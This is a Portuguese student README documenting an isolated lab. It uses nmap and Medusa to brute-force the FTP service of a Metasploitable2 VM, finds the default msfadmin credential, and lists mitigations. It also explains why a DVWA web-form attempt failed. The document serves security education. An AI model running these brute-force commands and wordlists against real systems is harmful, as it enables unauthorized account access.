# Simulação de Ataque de Força Bruta em FTP com Kali Linux e Medusa

> Projeto prático do desafio **"Ataques de Força Bruta com Kali Linux e Medusa"** (Digital Innovation One), feito por **André Felipe Pereira Barbosa**, estudante de Sistemas de Informação na UNIMONTES.

Este repositório documenta a configuração de um laboratório isolado para simular e estudar um ataque de **força bruta** contra um serviço **FTP**, usando o **Medusa** no **Kali Linux**, com alvo o **Metasploitable 2**. O objetivo é didático: entender como o ataque funciona, como detectá-lo e, principalmente, como **mitigá-lo**.

> ⚠️ **Uso ético**: todos os testes aqui foram feitos em uma máquina virtual isolada, criada propositalmente vulnerável para fins de estudo (Metasploitable2). Nunca utilize essas técnicas contra sistemas que não sejam seus ou para os quais você não tenha autorização explícita por escrito. Força bruta não autorizada contra sistemas de terceiros é crime.

---

## Sumário

- [1. Visão geral do ambiente](#1-visão-geral-do-ambiente)
- [2. Configuração da rede (VirtualBox)](#2-configuração-da-rede-virtualbox)
- [3. Solução de problemas comuns do Metasploitable2](#3-solução-de-problemas-comuns-do-metasploitable2)
- [4. Reconhecimento (ping + Nmap)](#4-reconhecimento-ping--nmap)
- [5. Força bruta em FTP com Medusa](#5-força-bruta-em-ftp-com-medusa)
- [6. Recomendações de mitigação](#6-recomendações-de-mitigação)
- [7. Estrutura do repositório](#7-estrutura-do-repositório)
- [8. Conclusões e reflexões sobre o processo](#8-conclusões-e-reflexões-sobre-o-processo)
- [9. Referências](#9-referências)

---

## 1. Visão geral do ambiente

| Componente | Função | IP (rede host-only) |
|---|---|---|
| Kali Linux | Máquina atacante — Nmap, Medusa | `192.168.56.10x` |
| Metasploitable 2 | Alvo vulnerável — FTP (vsftpd) | `192.168.56.101` |

**Ferramentas usadas:**

- `VirtualBox` — virtualização das duas máquinas
- `Kali Linux` — distribuição de pentest
- `Medusa` — ferramenta de força bruta multi-protocolo
- `Nmap` — reconhecimento e mapeamento de portas/serviços

---

## 2. Configuração da rede (VirtualBox)

Para o laboratório funcionar com segurança (sem expor o tráfego de ataque para fora da sua máquina), as duas VMs ficam em uma **rede interna Host-Only**:

1. No VirtualBox: `Arquivo > Preferências de Rede > Redes Somente-Anfitrião` → criar uma rede (ex: `vboxnet0`, faixa `192.168.56.0/24`).
2. Em **cada VM** (Kali e Metasploitable2): `Configurações > Rede > Adaptador 1` → **Habilitado**, conectado a **"Rede Exclusiva do Hospedeiro (Host-Only)"**, selecionando a rede criada no passo 1.
3. Ligue as duas VMs e confirme o IP de cada uma:
   - No Kali: `ip a` (interface `eth0`/`enp0s3`)
   - No Metasploitable2: login `msfadmin` / senha `msfadmin` (credencial padrão, documentada oficialmente) → `ifconfig` (**não** `ipconfig` — esse é comando do Windows)

---

## 3. Solução de problemas comuns do Metasploitable2

A VM do Metasploitable2 é uma imagem antiga (Ubuntu 8.04, kernel 2.6.24) e costuma travar o boot em configurações padrão de VirtualBox modernas. Problemas enfrentados e soluções que funcionaram:

| Sintoma | Causa | Solução |
|---|---|---|
| Boot trava indefinidamente em "Starting up..." no console | **2 ou mais CPUs atribuídas à VM** — esse kernel antigo não lida bem com múltiplos núcleos | Em `Configurações > Sistema > Processador`, deixar **1 CPU** |
| "FATAL: No bootable medium found" | Disco `.vmdk` não anexado corretamente | Em `Configurações > Armazenamento`, confirmar que o `Metasploitable.vmdk` está anexado ao controlador SATA/IDE |
| Sem rede / `ifconfig` não mostra IP | Adaptador não está em Host-Only, ou interface down | `sudo dhclient eth0` dentro da VM; confirmar o adaptador no VirtualBox |

Outros ajustes que também ajudam nesse tipo de imagem antiga, caso o problema persista mesmo com 1 CPU: desabilitar **I/O APIC** (`Sistema > Placa-mãe`) e trocar a **Interface de Paravirtualização** para "Legada" (`Sistema > Aceleração`).

---

## 4. Reconhecimento (ping + Nmap)

Script: [`scripts/01_descobrir_host.sh`](scripts/01_descobrir_host.sh)

### 4.1 Confirmar conectividade

Primeiro passo real do laboratório: confirmar que o Kali enxerga o Metasploitable2 na rede host-only.

```bash
ping -c 3 192.168.56.101
```

![Ping confirmando conectividade com o Metasploitable2](images/01-ping.png)

3 pacotes enviados, 3 recebidos, 0% de perda — host acessível.

### 4.2 Mapear portas e serviços

```bash
nmap -v -p 21,22,80,445,139 192.168.56.101
```

![Nmap mapeando portas abertas no Metasploitable2](images/02-nmap.png)

**Saída real obtida:**

```
PORT    STATE SERVICE
21/tcp  open  ftp
22/tcp  open  ssh
80/tcp  open  http
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds
```

Confirmado: a porta FTP (21) está aberta — alvo do ataque a seguir.

---

## 5. Força bruta em FTP com Medusa

Script de referência: [`scripts/02_ftp_bruteforce.sh`](scripts/02_ftp_bruteforce.sh)

### 5.1 Tentativa manual (sem sucesso)

Antes de automatizar, testei uma tentativa manual de login para confirmar que o serviço realmente exige autenticação válida:

```bash
ftp 192.168.56.101
Name (192.168.56.101:andre): andre
Password: admin
530 Login incorrect.
```

![Tentativa manual de FTP falhando](images/03-ftp-tentativa-falha.png)

Como esperado, a combinação "chutada" não funcionou — é exatamente o cenário que o Medusa automatiza em escala.

### 5.2 Criação das wordlists

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

![Criação das wordlists de usuários e senhas](images/04-criacao-wordlists.png)

> Versões destes arquivos estão versionadas em [`wordlists/usuarios.txt`](wordlists/usuarios.txt) e [`wordlists/senhas.txt`](wordlists/senhas.txt).

### 5.3 Ataque de força bruta com Medusa

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

| Flag | Significado |
|---|---|
| `-h` | host alvo |
| `-U` / `-P` | wordlist de usuários / senhas |
| `-M ftp` | módulo de ataque (protocolo FTP) |
| `-t 6` | 6 threads simultâneas, testando as 16 combinações (4 usuários × 4 senhas) |

![Medusa testando as combinações usuário/senha contra o FTP](images/05-medusa-ataque.png)

**Resultado obtido:**

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

![Medusa encontra a credencial válida: msfadmin / msfadmin](images/06-medusa-resultado-sucesso.png)

Credencial válida encontrada por força bruta em poucos segundos: **`msfadmin` / `msfadmin`**.

### 5.4 Validação do acesso encontrado

Com a credencial revelada pelo Medusa, validei o acesso real ao serviço:

```bash
ftp 192.168.56.101
Name (192.168.56.101:andre): msfadmin
Password: ********
230 Login successful.
Remote system type is UNIX.
```

![Login FTP bem-sucedido com a credencial encontrada](images/07-ftp-login-sucesso.png)

Acesso confirmado — a conta `msfadmin` do Metasploitable2 estava protegida apenas por uma senha fraca e previsível, exatamente o tipo de falha que uma política de senha forte + bloqueio por tentativas (ver [mitigações](#6-recomendações-de-mitigação)) teria impedido.

---

## 6. Recomendações de mitigação

Resumo completo em [`docs/mitigacoes.md`](docs/mitigacoes.md). Destaques:

- Desabilitar login anônimo e usar FTPS/SFTP (tráfego cifrado) em vez de FTP puro.
- Rate limiting / `fail2ban` para bloquear IP após N tentativas falhas.
- Política de senha forte — a credencial encontrada aqui (`msfadmin`) é exatamente o tipo de senha fraca e previsível que deveria ser banida por política.
- Monitoramento dos logs de autenticação para detectar picos de tentativas.
- Nunca usar credenciais padrão em ambientes reais.

---

## 7. Estrutura do repositório

```
brute-force-medusa/
├── README.md                      # este arquivo
├── wordlists/
│   ├── usuarios.txt
│   ├── senhas.txt
│   └── README.md
├── scripts/
│   ├── 01_descobrir_host.sh       # ping + nmap
│   └── 02_ftp_bruteforce.sh       # ataque de força bruta em FTP
├── docs/
│   └── mitigacoes.md
└── images/                        # capturas de tela reais do laboratório
```

---

## 8. Conclusões e reflexões sobre o processo

O laboratório confirmou, na prática, como um serviço protegido só por uma senha fraca cai em segundos a um ataque de dicionário simples: com 4 usuários e 4 senhas (16 combinações), o Medusa encontrou a credencial válida quase imediatamente. A defesa mais eficaz não é um único controle, mas a combinação de senha forte, limitação de tentativas e monitoramento ativo dos logs.

Este repositório cobre apenas o cenário de **FTP**, concluído com sucesso de ponta a ponta (reconhecimento → ataque → validação do acesso). Os cenários de DVWA e SMB não foram adiante, pelo motivo abaixo.

### Por que o laboratório parou no FTP

Ao tentar o cenário do DVWA seguindo o código passado em aula, o comando usado pela professora (módulo `-M http` do Medusa, com parâmetros `-m PAGE`/`-m FORM`/`-m FAIL`) **não existe nessa forma** — `http` é o módulo de autenticação HTTP Basic/Digest, não de formulário web, e nenhuma daquelas três diretivas é reconhecida por ele. Na prática, o Medusa nunca chegou a enviar o formulário de login de verdade: como o DVWA responde `200 OK` para qualquer requisição à página, o módulo `http` interpretou **toda** combinação de usuário/senha como sucesso — inclusive combinações claramente erradas. Ou seja, o código "encontrava" login e senha para todas as tentativas, mas nenhuma delas de fato funcionava ao testar o acesso manualmente — era um falso positivo, não um ataque real.

O módulo correto seria o `web-form`, com as diretivas `FORM`, `FORM-DATA` e `DENY-SIGNAL`, além da necessidade de capturar o cookie de sessão (`PHPSESSID`) e o token CSRF (`user_token`) do DVWA antes de cada tentativa — nenhum desses detalhes foi explicado em aula.

Diante disso, e sem sentir que o acompanhamento da professora estava realmente agregando entendimento sobre a ferramenta (ao contrário dos módulos anteriores da trilha, conduzidos por professores que dominavam as ferramentas e explicavam o raciocínio por trás de cada comando), optei por não seguir para a etapa de SMB e fechar a entrega com o que foi de fato validado e compreendido: o ataque de força bruta em FTP, documentado de ponta a ponta neste repositório.

---

## 9. Referências

- [Medusa – Documentação oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Kali Linux – Site oficial](https://www.kali.org/)
- [Nmap – Manual oficial](https://nmap.org/book/)
- [Metasploitable2 – Rapid7 Docs](https://docs.rapid7.com/metasploit/metasploitable-2/)
- Desafio original: Digital Innovation One (DIO) — trilha de Segurança da Informação
